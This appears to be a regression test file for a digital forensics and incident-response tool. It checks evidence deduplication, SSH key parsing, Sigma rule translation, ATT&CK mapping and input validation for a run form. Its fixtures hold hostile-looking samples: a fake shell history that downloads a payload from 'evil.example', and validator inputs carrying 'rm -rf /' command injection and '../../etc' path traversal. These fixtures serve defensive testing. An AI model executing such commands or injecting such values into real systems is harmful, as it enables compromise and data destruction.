"""Regression tests for the things this project has actually got wrong.

    python tests/test_framework.py

Every test below exists because a real defect shipped, not because a checklist
said to test something. Each one names the defect it guards against, so a
failure tells you what broke rather than only that something did.

No pytest and no fixtures on purpose: this has to be runnable on a fresh
analysis VM with nothing installed but the project's own dependencies.
"""
import base64
import hashlib
import os
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

PASS, FAIL = [], []


def check(name, condition, detail=""):
    (PASS if condition else FAIL).append((name, detail))
    print(f"  [{'ok  ' if condition else 'FAIL'}] {name}"
          + (f"\n         {detail}" if detail and not condition else ""))


def section(title):
    print(f"\n{title}\n{'-' * len(title)}")


# ==========================================================================
# 1. Shell history: repeated commands must survive deduplication
# ==========================================================================
# DEFECT: .bash_history has no timestamps unless HISTTIMEFORMAT is set, so
# dedup_key() hashed identical content for two runs of the same command and
# dropped the second. On CASE_L1 that silently lost 5 of 67 commands.
def test_shell_history_keeps_repeats():
    section("shell history -- repeated commands are evidence")
    from normalization.linux_specs import parse_shell_history
    from normalization.normalizer import build_record

    history = ("ls\n"
               "wget http://evil.example/payload\n"
               "ls\n"
               "wget http://evil.example/payload\n"
               "wget http://evil.example/payload\n")

    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "home" / "victim" / ".bash_history"
        path.parent.mkdir(parents=True)
        path.write_text(history, encoding="utf-8")

        records = list(parse_shell_history(path, "testhost"))
        check("parser yields one record per command",
              len(records) == 5, f"got {len(records)}, expected 5")

        keys = [build_record(r, path, i, source_id=1, case_id="T")["dedup_key"]
                for i, r in enumerate(records)]
        check("five commands produce five distinct dedup keys",
              len(set(keys)) == 5,
              f"{len(set(keys))} unique of 5 -- repeated commands are being "
              f"collapsed, so 'ran three times' reads as 'ran once'")

        wget = [r for r in records if "payload" in r["description"]]
        check("all three runs of the same download survive",
              len(wget) == 3, f"got {len(wget)}")


# ==========================================================================
# 2. authorized_keys: two different keys must not collapse into one
# ==========================================================================
# DEFECT: the record stored key TYPE and comment but never the key material,
# so two commentless ed25519 keys were byte-identical records and one was
# deduplicated away -- on the artifact that answers "did they add a backdoor?"
def _fake_key(seed, keytype="ssh-ed25519", comment=""):
    blob = base64.b64encode(hashlib.sha256(seed.encode()).digest() * 2).decode()
    return f"{keytype} {blob} {comment}".strip()


def test_authorized_keys_distinguishes_keys():
    section("authorized_keys -- distinct keys stay distinct")
    from normalization.linux_specs import parse_authorized_keys
    from normalization.normalizer import build_record

    content = _fake_key("attacker") + "\n" + _fake_key("legitimate") + "\n"

    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "home" / "victim" / ".ssh" / "authorized_keys"
        path.parent.mkdir(parents=True)
        path.write_text(content, encoding="utf-8")

        records = list(parse_authorized_keys(path, "testhost"))
        check("both keys parsed", len(records) == 2, f"got {len(records)}")

        keys = [build_record(r, path, i, source_id=1, case_id="T")["dedup_key"]
                for i, r in enumerate(records)]
        check("two different keys produce two dedup keys",
              len(set(keys)) == 2,
              "identical keys -- one authorized_key would be lost on ingest")

        prints = [r["raw_data"].get("fingerprint") for r in records]
        check("each record carries an SSH fingerprint",
              all(p and p.startswith("SHA256:") for p in prints),
              f"got {prints}")
        check("fingerprints differ", len(set(prints)) == 2)


# ==========================================================================
# 3. Deduplication still WORKS -- the fixes must not disable it
# ==========================================================================
# The point of the two fixes above is to stop over-deduplication. If they
# turned dedup off entirely, artifact counts would inflate and re-ingesting a
# case would double it. This is the guard on the guard.
def test_dedup_still_collapses_true_duplicates():
    section("deduplication still collapses genuinely identical records")
    from normalization.normalizer import dedup_key

    same_a = dedup_key("C", "h", "registry_run", "2024-01-01T00:00:00Z",
                       "Run key -> evil.exe", raw={"value": "evil.exe"})
    same_b = dedup_key("C", "h", "registry_run", "2024-01-01T00:00:00Z",
                       "Run key -> evil.exe", raw={"value": "evil.exe"})
    check("identical records hash identically", same_a == same_b)

    other = dedup_key("C", "h", "registry_run", "2024-01-01T00:00:00Z",
                      "Run key -> other.exe", raw={"value": "other.exe"})
    check("different records hash differently", same_a != other)

    other_case = dedup_key("C2", "h", "registry_run", "2024-01-01T00:00:00Z",
                           "Run key -> evil.exe", raw={"value": "evil.exe"})
    check("the same artifact in two cases is two artifacts",
          same_a != other_case)


# ==========================================================================
# 4. Windows normalisation is untouched by the Linux parser changes
# ==========================================================================
# The Linux fixes live in linux_specs.py precisely so normalizer.py -- shared
# with every Windows ingestor -- did not have to change. This proves it.
def test_windows_normalisation_unaffected():
    section("windows normalisation unaffected")
    from normalization.normalizer import build_record, normalize_timestamp

    check("EZ-tools timestamp still parses",
          bool(normalize_timestamp("2024-03-12 08:15:33.123456",
                                   field="executed")))
    check("ISO-8601 with Z still parses",
          bool(normalize_timestamp("2024-03-12T08:15:33Z", field="executed")))

    rec = {
        "artifact_type": "registry_run", "host": "FLARE-VM",
        "source": "NTUSER.DAT", "description": r"Run -> C:\Temp\evil.exe",
        "timestamps": [("modified", "2024-03-12 08:15:33.000000")],
        "raw_data": {"value": r"C:\Temp\evil.exe"},
    }
    built = build_record(rec, Path("NTUSER.DAT"), 0, source_id=1, case_id="C")
    for field in ("dedup_key", "artifact_type", "description",
                  "timestamp_utc", "events"):
        check(f"build_record still produces {field}", field in built)
    check("primary event is flagged",
          any(e[2] == 1 for e in built["events"]), str(built["events"]))


# ==========================================================================
# 5. Sigma translation kept the ALL semantics
# ==========================================================================
# DEFECT: `|contains|all` was emitted as contains_any, so a rule requiring six
# substrings fired on any one of them. 12,640 of 17,815 detections in CASE03
# came from this. The translator was fixed but the GENERATED FILE was stale --
# which is why this checks the file, not the code.
def _uses_contains_all(path):
    """Ignoring comments: SigmaHQ keeps disabled filters commented out, and
    counting those flags correctly-translated rules as broken."""
    with open(path, encoding="utf-8") as handle:
        for line in handle:
            if line.lstrip().startswith("#"):
                continue
            if "contains|all" in line.split("#")[0]:
                return True
    return False


def _operators(node, found):
    if isinstance(node, dict):
        for key, value in node.items():
            if key not in ("field", "all", "any"):
                found.add(key)
            _operators(value, found)
    elif isinstance(node, list):
        for value in node:
            _operators(value, found)
    return found


def test_sigma_translation():
    section("sigma translation -- |contains|all kept its meaning")
    import yaml

    derived = ROOT / "rules" / "yaml" / "sigma_derived.yaml"
    sources = ROOT / "rules" / "_sources" / "sigmahq"
    if not derived.is_file():
        print("  [skip] no sigma_derived.yaml -- nothing imported yet")
        return
    if not sources.is_dir():
        print("  [skip] no SigmaHQ clone to compare against")
        return

    with open(derived, encoding="utf-8") as handle:
        docs = [d for d in yaml.safe_load_all(handle) if d]

    broken, checked = [], 0
    for doc in docs:
        src = doc.get("sigma_source")
        if not src:
            continue
        path = sources / src.replace("\\", os.sep)
        if not path.exists() or not _uses_contains_all(path):
            continue
        checked += 1
        ops = (_operators(doc.get("match") or {}, set())
               | _operators(doc.get("exclude") or [], set()))
        if "contains_all" not in ops:
            broken.append(doc["id"])

    check(f"{checked} imported rules use |contains|all upstream", checked > 0,
          "none found -- is the SigmaHQ clone complete?")
    check("all of them kept contains_all", not broken,
          f"{len(broken)} lost it, e.g. {broken[:5]}. Regenerate: "
          f"python -m detection.sigma_translator --sigma "
          f"rules/_sources/sigmahq --verify CASE01")


# ==========================================================================
# 6. ATT&CK mapping is internally consistent
# ==========================================================================
# DEFECT: TACTIC used to map one technique to one tactic. Several techniques
# genuinely belong to more than one, and the Navigator layer was wrong for
# those. It is now 1:many -- this keeps it that way.
def test_attack_mapping():
    section("ATT&CK mapping consistency")
    from mitre.attack_mapper import COVERAGE, TACTICS, TECHNIQUES

    check("every technique with a tactic has a name",
          not (set(TACTICS) - set(TECHNIQUES)),
          f"missing names: {sorted(set(TACTICS) - set(TECHNIQUES))[:5]}")
    check("every named technique has at least one tactic",
          not (set(TECHNIQUES) - set(TACTICS)),
          f"missing tactics: {sorted(set(TECHNIQUES) - set(TACTICS))[:5]}")
    check("tactics are lists, not bare strings",
          all(isinstance(v, list) for v in TACTICS.values()),
          "a 1:1 mapping silently drops a technique's other tactics")

    covered = {t for techs in COVERAGE.values() for t in techs}
    unknown = sorted(covered - set(TECHNIQUES))
    check("COVERAGE references only known techniques", not unknown,
          f"unknown: {unknown[:5]}")


# ==========================================================================
# 7. Detection rules load and are well formed
# ==========================================================================
def test_rules_load():
    section("detection rules load and validate")
    from detection.engine import load_rules

    rules = load_rules()
    check("rules load at all", len(rules) > 0, f"loaded {len(rules)}")

    ids = [r["id"] for r in rules]
    duplicates = {i for i in ids if ids.count(i) > 1}
    check("rule IDs are unique", not duplicates,
          f"duplicates: {sorted(duplicates)[:5]} -- a duplicate ID makes one "
          f"rule silently shadow another")

    missing = [r["id"] for r in rules if not r.get("match")]
    check("every rule has a match block", not missing,
          f"{len(missing)} without one: {missing[:5]}")

    no_sev = [r["id"] for r in rules
              if r.get("severity") not in
              ("critical", "high", "medium", "low", "info")]
    check("every rule has a valid severity", not no_sev,
          f"{len(no_sev)} bad: {no_sev[:5]}")


# ==========================================================================
# 8. Dashboard: read-only, and its queries run
# ==========================================================================
def test_dashboard():
    section("dashboard")
    from dashboard import queries, runner

    source = (ROOT / "dashboard" / "queries.py").read_text(encoding="utf-8")
    writes = [w for w in ("INSERT ", "UPDATE ", "DELETE ", "DROP ", "ALTER ")
              if w in source.upper()]
    check("queries.py contains no write statements", not writes,
          f"found {writes} -- the dashboard must never modify evidence")

    # The report and the dashboard must agree on what counts as an alert.
    # They are two files with two SQL statements, and nothing but this check
    # stops one being changed without the other -- which is exactly what
    # happened: the dashboard moved to critical+high while the report stayed
    # on critical only, so the same case told two different stories.
    report = (ROOT / "reporting" / "report_generator.py").read_text(
        encoding="utf-8")
    alerts_sql = report[report.find("def _alerts("):][:2600]
    for severity in queries.ALERT_SEVERITIES:
        check(f"report_generator alerts on {severity!r} too",
              f"'{severity}'" in alerts_sql,
              f"dashboard alerts on {list(queries.ALERT_SEVERITIES)} but "
              f"report_generator._alerts() does not mention {severity!r} -- "
              f"the two disagree about what raises an alert")
    for engine in queries.ALERT_ENGINES:
        check(f"report_generator alerts on engine {engine!r} too",
              f"'{engine}'" in alerts_sql,
              f"dashboard alerts on every {engine} but report_generator "
              f"does not -- a cross-row finding would appear in one and not "
              f"the other")

    cases = queries.cases()
    if not cases:
        print("  [skip] no cases in the database")
    else:
        case_id = cases[0]["case_id"]
        data = queries.overview(case_id)
        check(f"overview({case_id}) returns counts",
              data["artifacts"] >= 0 and data["rules_loaded"] > 0)
        stray = [a for a in data["alerts"]
                 if a["severity"] not in queries.ALERT_SEVERITIES
                 and a["engine"] not in queries.ALERT_ENGINES]
        check("every alert is critical/high or a correlation", not stray,
              f"{[(a['rule_id'], a['severity'], a['engine']) for a in stray[:3]]}"
              f" -- something is alerting that neither rule admits")
        check("rules_fired never exceeds rules_loaded",
              data["rules_fired"] <= data["rules_loaded"],
              f"{data['rules_fired']} of {data['rules_loaded']} -- non-YAML "
              f"engines are leaking into the count")

    # The run form is the only thing in the project that takes input from a
    # browser and turns it into a privileged command line.
    # Spaces are NOT tested here: config._safe() keeps "-_. " deliberately, so
    # "FLARE VM" is a legal host name and rejecting it would be this test
    # inventing a rule the project does not have. What must be rejected is
    # anything _safe() would silently REWRITE -- because then the evidence
    # would land somewhere other than the path the UI showed the analyst.
    for bad, why in [
        ({"case": "../../etc", "host": "h", "platform": "windows",
          "source": "C:"}, "path traversal in the case id"),
        ({"case": "C", "host": "h;rm -rf /", "platform": "windows",
          "source": "C:"}, "shell metacharacters in the hostname"),
        ({"case": "a/b", "host": "h", "platform": "windows",
          "source": "C:"}, "a separator in the case id"),
        ({"case": "C", "host": "h", "platform": "windows"},
         "no source volume"),
        ({"case": "C", "host": "h", "platform": "linux"},
         "no UAC path"),
        ({"case": "C", "host": "h", "platform": "solaris",
          "source": "C:"}, "an unknown platform"),
    ]:
        try:
            runner.validate(bad)
            check(f"rejects {why}", False, f"accepted {bad}")
        except runner.ValidationError:
            check(f"rejects {why}", True)

    stages = runner.build_stages(runner.validate(
        {"case": "C", "host": "h", "platform": "windows", "source": "C:"}))
    check("a valid form builds four stages",
          [n for n, _ in stages] == ["acquire", "ingest", "detect", "report"],
          str([n for n, _ in stages]))


def main():
    print(f"MiniDFIR regression tests\nrepo: {ROOT}")
    for test in (test_shell_history_keeps_repeats,
                 test_authorized_keys_distinguishes_keys,
                 test_dedup_still_collapses_true_duplicates,
                 test_windows_normalisation_unaffected,
                 test_sigma_translation,
                 test_attack_mapping,
                 test_rules_load,
                 test_dashboard):
        try:
            test()
        except Exception as exc:                       # noqa: BLE001
            check(f"{test.__name__} raised", False,
                  f"{type(exc).__name__}: {exc}")

    print(f"\n{'=' * 60}\n{len(PASS)} passed, {len(FAIL)} failed")
    for name, detail in FAIL:
        print(f"  FAIL  {name}\n        {detail}")
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
